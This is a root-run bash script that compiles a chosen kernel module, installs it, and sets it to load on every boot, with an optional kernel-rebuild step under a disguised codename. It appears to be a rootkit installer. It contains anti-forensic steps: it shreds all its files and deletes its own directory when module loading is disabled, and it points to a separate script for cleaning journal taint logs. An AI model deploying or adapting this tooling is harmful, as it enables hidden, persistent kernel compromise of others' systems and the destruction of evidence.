#!/bin/bash

if [ "$(id -u)" -ne 0 ]; then
    echo "[!] This script must be run as root."
    exit 1
fi

if [ "$(cat /proc/sys/kernel/modules_disabled)" -eq 1 ]; then
    echo "[!] Kernel module loading is disabled on this system."
    echo "[*] Shredding all files and removing current directory..."

    find . -type f -exec shred -u {} \;

    find . -depth -type d -exec rm -rf {} +

    dir_to_delete="$(basename "$PWD")"
    cd ..
    rm -rf "$dir_to_delete"

    echo "[*] Done. Exiting."
    exit 1
fi



KERNEL_PERSIST=0
PERSIST_YES=0
PERSIST_CODENAME="kmod-sync"

while [[ $# -gt 0 ]]; do
    case "$1" in
        --persist-kernel|-k) KERNEL_PERSIST=1; shift ;;
        --yes|-y) PERSIST_YES=1; shift ;;
        --persist-codename) PERSIST_CODENAME="${2:-$PERSIST_CODENAME}"; shift 2 ;;
        -h|--help)
            echo "Usage: sudo bash load_and_persistence.sh [--persist-kernel] [--yes] [--persist-codename NAME]"
            exit 0 ;;
        *) echo "unknown option: $1" >&2; exit 1 ;;
    esac
done

read -p "Enter the directory of the LKM: " LKM_DIR
if [ ! -d "$LKM_DIR" ]; then
    echo "[!] Directory '$LKM_DIR' not found."
    exit 1
fi

read -p "Enter the module name (without .ko): " MODULE_NAME

MODULE_DIR="/usr/lib/modules/$(uname -r)/kernel"
CONF_DIR="/etc/modules-load.d"

echo "[*] Compiling the module in $LKM_DIR..."
make -C "$LKM_DIR"
if [ $? -ne 0 ]; then
    echo "[!] Module compilation failed."
    exit 1
fi

KO_FILE="$LKM_DIR/$MODULE_NAME.ko"
if [ ! -f "$KO_FILE" ]; then
    echo "[!] Compiled file '$KO_FILE' not found."
    exit 1
fi

mkdir -p "$MODULE_DIR"
mkdir -p "$CONF_DIR"

echo "[*] Copying $KO_FILE to $MODULE_DIR..."
cp "$KO_FILE" "$MODULE_DIR/$MODULE_NAME.ko"

echo "[*] Running depmod..."
depmod

echo "[*] Setting up persistence..."
echo "$MODULE_NAME" > "$CONF_DIR/$MODULE_NAME.conf"

if lsmod | grep -q "^$MODULE_NAME"; then
    echo "[!] Module already loaded. Removing first..."
    rmmod "$MODULE_NAME"
fi

insmod "$MODULE_DIR/$MODULE_NAME.ko"
if [ $? -eq 0 ]; then
    echo "[+] Module '$MODULE_NAME' loaded successfully!"
else
    echo "[!] Failed to load the module."
fi

echo "[*] Module installed, loaded, and set to load on boot."

echo "[*] Now run 'sudo bash scripts/journal.sh' for clean journal taint logs"

if [[ "$KERNEL_PERSIST" == "1" ]]; then
    if [[ -f "$LKM_DIR/kernel-rebuild.sh" ]]; then
        kr_args=(--install --name "$MODULE_NAME" --codename "$PERSIST_CODENAME")
        [[ "$PERSIST_YES" == "1" ]] && kr_args+=(--yes)
        bash "$LKM_DIR/kernel-rebuild.sh" "${kr_args[@]}"
    else
        echo "[!] kernel-rebuild.sh no encontrado en $LKM_DIR; no se instala la persistencia por cambio de kernel"
    fi
fi
